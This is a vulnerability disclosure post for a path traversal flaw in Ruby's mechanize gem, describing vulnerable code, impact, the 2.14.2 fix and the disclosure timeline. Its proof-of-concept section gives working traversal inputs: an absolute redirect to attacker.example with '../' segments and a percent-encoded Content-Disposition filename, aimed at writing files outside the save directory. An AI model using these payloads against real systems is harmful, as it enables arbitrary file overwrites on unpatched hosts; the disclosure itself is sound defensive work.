---
title: "GHSA-hxgc-9476-fc65: Path Traversal in Ruby's mechanize Gem Lets Remote Servers Write Files Outside the Save Directory"
tags: [ghsa, ruby, appsec, path traversal, input validation]
description: GHSA-hxgc-9476-fc65 - a malicious server could make mechanize's FileSaver and DirectorySaver write files outside the save directory. Fixed in 2.14.2.
---

**GHSA-hxgc-9476-fc65** · CWE-22 (Path Traversal) · CVSS 3.1: **5.3 (Medium)**
`AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:H/A:N`

- **Affected:** all releases of `mechanize` through **2.14.1**
- **Fixed in:** **2.14.2**
- **CVE:** requested via GitHub, not yet assigned at the time of writing (I'll update this post when it is)

## TL;DR

`mechanize`'s optional auto-save feature (`FileSaver` / `DirectorySaver`) derives the on-disk save path from server-controlled data, the response URL and the `Content-Disposition` filename, and only sanitizes the *last* path component before writing. An attacker-controlled redirect or filename containing `..` segments survives into the write path. A malicious or compromised server can make `mechanize` write a file **outside** the directory the application intended, with attacker-controlled contents.

That is not code execution by itself, but an arbitrary file write is a well-known stepping stone to it, depending on what is writable on the host.

It needs the application to have opted into one of the auto-save parsers. It is not exploitable in mechanize's default "fetch a page into memory" mode, which is why it is rated Medium rather than higher.

## Background

`mechanize` is a long-standing Ruby gem for programmatic web browsing and scraping. It ships two optional "pluggable parsers" that save HTTP responses straight to disk instead of returning them in memory:

- `Mechanize::FileSaver` saves responses as a tree, `<host>/<url path>`, relative to the current working directory.
- `Mechanize::DirectorySaver` saves into a configured directory, optionally decoding the `Content-Disposition` filename first (`decode_filename: true`).

Both exist so a consumer can register `agent.pluggable_parser['some/content-type'] = Mechanize::FileSaver` and have matching responses written automatically during a crawl.

## The vulnerability

The filename sanitizer, `Mechanize::Parser#extract_filename`, only cleans the **final** component of the path (code abridged, line numbers from 2.14.1):

```ruby
# lib/mechanize/parser.rb
filename.rpartition(/[\\\/]/).last            # keep only the last segment  (line 128)
filename.tr "\x00-\x20<>:\"/\\|?*", '_'       # strip separators from it    (line 142)
```

Note that `.` and `%` are not stripped. That matters for two independent vectors that share this root cause.

### Vector A: `FileSaver`, no non-default option needed

`FileSaver` always saves in the full-path layout, so the earlier URL segments are spliced into the save path without going through the sanitizer at all:

```ruby
# lib/mechanize/parser.rb
path = uri.path.split(/\//)                   # line 114: raw, unsanitized
@filename = File.join @uri.host, path, filename   # line 145
```

Separately, mechanize's URL-resolution code only strips RFC 3986 dot-segments (`..`) from *relative* redirects and links:

```ruby
# lib/mechanize/http/agent.rb
if uri.relative?                              # line 772
  uri.path.sub!(/^(\/\.\.)+(?=\/)/, '')       # lines 787-794, relative only
end
```

An **absolute** redirect `Location` keeps its `..` intact. Chain the two together: a server replies with an absolute redirect containing `..`, mechanize's default `redirect_ok = true` follows it unmodified, and `extract_filename` splices the untouched path into the save location.

### Vector B: `DirectorySaver` with `decode_filename: true` (non-default)

This option re-runs the already-sanitized filename through `CGI.unescape`, *after* sanitization rather than before it. That turns percent-encoded `%2f` and `%2e` back into `/` and `.`:

```ruby
# lib/mechanize/directory_saver.rb
@filename = CGI.unescape(@filename) if self.class.decode_filename?   # line 67: re-introduces separators post-sanitize
path = File.join directory, @filename                                # line 68
```

A header like `Content-Disposition: attachment; filename="..%2F..%2F..%2Ftmp%2Fevil.bin"` survives `extract_filename`'s `tr` (which doesn't touch `%`), then gets turned back into a real `../../../tmp/evil.bin` by the unescape.

### The shared sink

Both vectors converge on the same place:

```ruby
# lib/mechanize/download.rb (Download#save!)
dirname = File.dirname filename
FileUtils.mkdir_p dirname                     # line 73
::File.open(filename, 'wb')                   # line 75: writes attacker-controlled bytes
```

## Impact

Arbitrary file write or overwrite, with the privileges of the process running mechanize, to a path outside the intended save location: the configured directory for `DirectorySaver`, or the current working directory for `FileSaver`. The contents are fully attacker-controlled (the HTTP response body). This is not code execution by itself, but writing to a cron file, a shell startup file, or an application config that the host later trusts commonly escalates it.

**Honest scoping:** the majority use of mechanize, scripting a known site and reading pages into memory, is unaffected. This requires the consumer to have registered an auto-saving parser, plus either an attacker-influenced redirect target (Vector A) or the non-default `decode_filename: true` (Vector B). That is why the agreed CVSS is 5.3 (`AC:H`). The severity was revised down from my initial 6.5 (`AC:L`) proposal for the same reason, and that revision was correct.

## Proof of concept

I reproduced both vectors in a Docker-isolated harness. It uses a raw-socket attacker server so the response can't be normalized before mechanize sees it, and all writes are contained to the container.

**Vector A**

```ruby
agent.pluggable_parser['application/octet-stream'] = Mechanize::FileSaver
agent.get('http://attacker.example/')
```

The attacker responds with:

```http
HTTP/1.1 302 Found
Location: http://attacker.example/x/../../../../../../../../../../../../../../tmp/pwned/evil.bin
```

mechanize auto-follows the redirect (default behavior), fetches the absolute URL with `..` intact, and writes the response body to `/tmp/pwned/evil.bin`, outside the intended save tree. (The number of `../` segments needed depends on how deep the current working directory is when the request is made, so that exact header won't work verbatim everywhere.)

**Vector B**

```ruby
agent.pluggable_parser['application/octet-stream'] =
  Mechanize::DirectorySaver.save_to('downloads', decode_filename: true)
```

The attacker responds `200` with:

```http
Content-Disposition: attachment; filename="..%2F..%2F..%2F..%2Ftmp%2Fpwned%2Fevil.bin"
```

Result: the file is written to `/tmp/pwned/evil.bin`, outside `downloads/`.

**Control:** the identical `..` payload sent as a *relative* redirect gets normalized and stays inside the sandbox. That confirms the defect is specifically that absolute URLs skip dot-segment normalization.

Observed output (mechanize 2.14.1, Ruby 3.3.13):

```text
# Vector A
/tmp/pwned/fs_evil.bin  [PWNED-BY-MECHANIZE-filesaver]    <- outside the sandbox
# Vector B
/tmp/pwned/cd_evil.bin  [PWNED-BY-MECHANIZE-dirsaver]     <- outside the sandbox
# Control (relative redirect, same payload)
-> normalized, stays inside the sandbox: SAFE
```

## Fix

Fixed in **2.14.2** ([PR #678](https://github.com/sparklemotion/mechanize/pull/678), commit `8c030226`):

- `remove_dot_segments` (RFC 3986 §5.2.4) is applied to the URL path before it is split and spliced into the save path.
- `DirectorySaver` now replaces `/` and `\` with `_` again *after* `CGI.unescape`, so decoding can no longer reintroduce separators. `..%2Foutside.html` is saved as `dir/.._outside.html`.
- A new `ensure_within` containment check runs in both savers and raises `Mechanize::Error` if a save path would land outside its root. For `FileSaver` it also rejects a host directory that escapes the current directory, such as the host `..`.

The maintainers deliberately left URL resolution alone: normalizing absolute URLs there, as browsers do, would change which path mechanize actually requests. The fix is at the save-path layer instead.

I verified the patch independently: both vectors are contained, and the relative-redirect control case is unchanged.

**If you use mechanize's `FileSaver` or `DirectorySaver`: upgrade to 2.14.2.**

## Timeline

- **2026-10-25:** reported privately via GitHub Security Advisories
- **2026-10-25 to 2026-10-26:** the maintainer acknowledged the report and reproduced both vectors independently, and the severity was revised to 5.3 (`AC:H`), an honest downgrade from my original 6.5 proposal
- **2026-10-26:** fix merged ([PR #678](https://github.com/sparklemotion/mechanize/pull/678)) and verified against the patch
- **2026-10-26:** GHSA-hxgc-9476-fc65 published and 2.14.2 released on RubyGems
- **CVE:** requested by the maintainer via GitHub's CNA, not yet assigned

## Credits

Found and reported by Sai Akshith Naeeni ([gilf0ile](https://github.com/gilf0ile)). Fixed by the mechanize maintainers ([sparklemotion/mechanize](https://github.com/sparklemotion/mechanize)).

## References

- [GHSA-hxgc-9476-fc65](https://github.com/sparklemotion/mechanize/security/advisories/GHSA-hxgc-9476-fc65)
- [Fix: sparklemotion/mechanize PR #678](https://github.com/sparklemotion/mechanize/pull/678)
